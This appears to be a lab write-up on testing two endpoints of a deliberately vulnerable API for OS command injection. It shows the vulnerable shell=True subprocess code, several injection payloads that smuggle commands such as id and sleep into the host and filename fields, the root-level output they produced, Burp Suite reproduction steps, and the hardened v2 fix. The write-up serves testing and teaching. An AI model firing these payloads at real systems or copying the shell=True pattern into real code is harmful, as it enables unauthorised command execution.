# 04 — OS command injection testing

Two endpoints shell out to the operating system and build the command from user
input with `shell=True`, so shell metacharacters are interpreted. Payload list:
[`../scripts/payloads/cmdi.txt`](../scripts/payloads/cmdi.txt). Automated with
[`../scripts/test_cmdi.py`](../scripts/test_cmdi.py).

## Root cause

```python
cmd = f"ping -c 1 -W 1 {host}"
subprocess.run(cmd, shell=True, ...)
```

With `shell=True`, characters like `;`, `&&`, `|`, `$(...)` and backticks are
parsed by `/bin/sh`, so anything after them runs as a separate command.

---

## CMDi-1 — Command injection via `host`

**Endpoint:** `POST /api/v1/devices/ping`

**Payload**
```json
{ "host": "127.0.0.1; id" }
```
**Observed** (`200 OK`)
```json
{"command": "ping -c 1 -W 1 127.0.0.1; id",
 "stdout": "uid=0(root) gid=0(root) groups=0(root)\n", "rc": 0}
```
Arbitrary commands run **as root**. `&&`, `|`, and `$(...)` work the same way.

---

## CMDi-2 — Time-based blind confirmation

Where output might not be returned, timing proves execution:

**Payload** `{"host": "127.0.0.1; sleep 3"}`
**Observed:** response delayed to **3.006 s** — the injected `sleep` ran.

---

## CMDi-3 — Command injection via `filename`

**Endpoint:** `POST /api/v1/export`

**Payload**
```json
{ "filename": "x.csv; id #" }
```
**Observed** (`200 OK`)
```json
{"stdout": "uid=0(root) gid=0(root) groups=0(root)\n", "stderr": ""}
```
`x.csv && ls /tmp #` lists the server's temp directory — a second RCE sink.

---

## Reproduce in Burp Suite

**Repeater** — send `POST /api/v1/devices/ping` with
`{"host":"127.0.0.1; id"}` and look for `uid=` in the response. For the blind
case, send `127.0.0.1; sleep 3` and watch Burp's response timer.

**Intruder** — load [`../scripts/payloads/cmdi.txt`](../scripts/payloads/cmdi.txt)
into the `host` or `filename` position; sort by response length (output-based) or
response time (the `sleep` payload stands out).

## Hardened result (v2)

v2 never uses a shell: `subprocess.run([...], shell=False)` with an argument
list, `host` must parse as a real IP (`ipaddress.ip_address`), and export uses
pure-Python file I/O behind a strict filename regex. Every payload returns `400`
(or runs with no injection). See [`week-6-report.md`](week-6-report.md)
F-08–F-09.
